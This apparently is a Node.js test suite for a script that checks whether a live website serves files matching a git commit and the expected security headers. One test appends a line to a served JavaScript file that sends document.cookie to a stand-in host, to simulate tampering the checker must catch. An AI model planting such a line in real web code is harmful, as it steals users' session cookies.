// The live check (scripts/verify-live.cjs), run against sites served from a small repository
// made here: one site is its newest commit, one an older commit, and three match no commit
// (a changed file, a missing file, a weaker header).

const assert = require('assert');
const { execFileSync, spawn } = require('child_process');
const fs = require('fs');
const http = require('http');
const os = require('os');
const path = require('path');
const { serveStatic } = require('../static');
const { SECURITY_HEADERS } = require('../security-headers');

const ROOT = path.resolve(__dirname, '..', '..');

function write(dir, rel, text) {
  fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
  fs.writeFileSync(path.join(dir, rel), text);
}

function git(dir, ...args) {
  return execFileSync('git', ['-c', 'user.name=Test', '-c', 'user.email=test@example.invalid', ...args], { cwd: dir, encoding: 'utf8' });
}

function makeRepo(dir) {
  for (const rel of ['scripts/verify-live.cjs', 'server/static.js', 'server/security-headers.js']) {
    write(dir, rel, fs.readFileSync(path.join(ROOT, rel)));
  }
  write(dir, 'client/index.html', '<!doctype html><title>Test</title><script type="module" src="app.js"></script>\n');
  write(dir, 'client/app.js', 'export const version = 1;\n');
  write(dir, 'client/fonts/face.woff2', 'not really a font');
  // Neither is served, so neither is compared.
  write(dir, 'client/notes.txt', 'private notes');
  write(dir, 'client/test/app.test.js', 'a test');
  git(dir, 'init', '-q');
  git(dir, 'add', '.');
  git(dir, 'commit', '-q', '-m', 'First');
  write(dir, 'client/app.js', 'export const version = 2;\n');
  git(dir, 'commit', '-q', '-am', 'Second');
}

function startSite() {
  const site = { root: null, headers: SECURITY_HEADERS };
  const server = http.createServer((req, res) => serveStatic(site.root, req, res, {
    setHeaders: (out) => {
      for (const [name, value] of Object.entries(site.headers)) out.setHeader(name, value);
    },
  }));
  return new Promise((resolve) => server.listen(0, '127.0.0.1', () => {
    site.url = `http://127.0.0.1:${server.address().port}`;
    site.close = () => new Promise((done) => server.close(done));
    resolve(site);
  }));
}

function check(repo, ...args) {
  return new Promise((resolve) => {
    const child = spawn(process.execPath, [path.join(repo, 'scripts', 'verify-live.cjs'), ...args], { stdio: ['ignore', 'pipe', 'pipe'] });
    let out = '';
    child.stdout.on('data', (d) => { out += d; });
    child.stderr.on('data', (d) => { out += d; });
    child.on('close', (code) => resolve({ code, out }));
  });
}

async function runVerifyLiveTestSuite() {
  const scratch = fs.mkdtempSync(path.join(os.tmpdir(), 'ephera-verify-live-'));
  const repo = path.join(scratch, 'repo');
  fs.mkdirSync(repo);
  makeRepo(repo);
  const site = await startSite();
  try {
    site.root = path.join(repo, 'client');
    let result = await check(repo, site.url);
    assert.strictEqual(result.code, 0, result.out);
    assert.match(result.out, /serves commit [0-9a-f]+ \(\d{4}-\d{2}-\d{2}\) Second/);
    assert.match(result.out, /That is the newest commit\./);
    assert.match(result.out, /All 3 files are the same byte for byte/);
    assert.ok(!result.out.includes('notes.txt') && !result.out.includes('app.test.js'), 'files that are not served are not compared');
    const sums = result.out.split('\n').filter((line) => /^[0-9a-f]{64} {2}/.test(line)).map((line) => line.slice(66));
    assert.deepStrictEqual(sums, ['app.js', 'fonts/face.woff2', 'index.html']);

    // A site still on the commit before.
    const older = path.join(scratch, 'older');
    fs.mkdirSync(older);
    execFileSync('tar', ['-x', '-C', older], { input: execFileSync('git', ['archive', 'HEAD~1', 'client'], { cwd: repo }) });
    site.root = path.join(older, 'client');
    result = await check(repo, site.url);
    assert.strictEqual(result.code, 0, result.out);
    assert.match(result.out, /serves commit [0-9a-f]+ \(\d{4}-\d{2}-\d{2}\) First/);
    assert.match(result.out, /That is 1 commit behind the newest/);

    // Only the newest commit is looked at when asked.
    result = await check(repo, site.url, '--commits', '1');
    assert.strictEqual(result.code, 1, result.out);

    // A file that is in no commit.
    const changed = path.join(scratch, 'changed');
    fs.cpSync(path.join(repo, 'client'), changed, { recursive: true });
    fs.appendFileSync(path.join(changed, 'app.js'), 'fetch("https://elsewhere.example/" + document.cookie);\n');
    site.root = changed;
    result = await check(repo, site.url);
    assert.strictEqual(result.code, 1, result.out);
    assert.match(result.out, /matches none of the newest 2 commits/);
    assert.match(result.out, / {2}app\.js \(different bytes\)/);

    // A file missing from the site.
    fs.copyFileSync(path.join(repo, 'client', 'app.js'), path.join(changed, 'app.js'));
    fs.rmSync(path.join(changed, 'fonts', 'face.woff2'));
    result = await check(repo, site.url);
    assert.strictEqual(result.code, 1, result.out);
    assert.match(result.out, / {2}fonts\/face\.woff2 \(the site answers 404\)/);

    // The same files under a weaker policy.
    site.root = path.join(repo, 'client');
    site.headers = { ...SECURITY_HEADERS, 'Content-Security-Policy': "default-src 'self'; script-src *" };
    result = await check(repo, site.url);
    assert.strictEqual(result.code, 1, result.out);
    assert.match(result.out, /header Content-Security-Policy differs/);
    site.headers = SECURITY_HEADERS;

    for (const args of [[], ['not a url'], ['ftp://example.com'], [site.url, '--commits', '0'], [site.url, 'extra']]) {
      result = await check(repo, ...args);
      assert.strictEqual(result.code, 2, `${JSON.stringify(args)}: ${result.out}`);
      assert.match(result.out, /^Usage:/, `${JSON.stringify(args)}: ${result.out}`);
    }
  } finally {
    await site.close();
    fs.rmSync(scratch, { recursive: true, force: true });
  }
}

module.exports = { runVerifyLiveTestSuite };

if (require.main === module) {
  runVerifyLiveTestSuite().then(() => console.log('--- LIVE CHECK TESTS PASSED ---'), (err) => {
    console.error(err);
    process.exitCode = 1;
  });
}
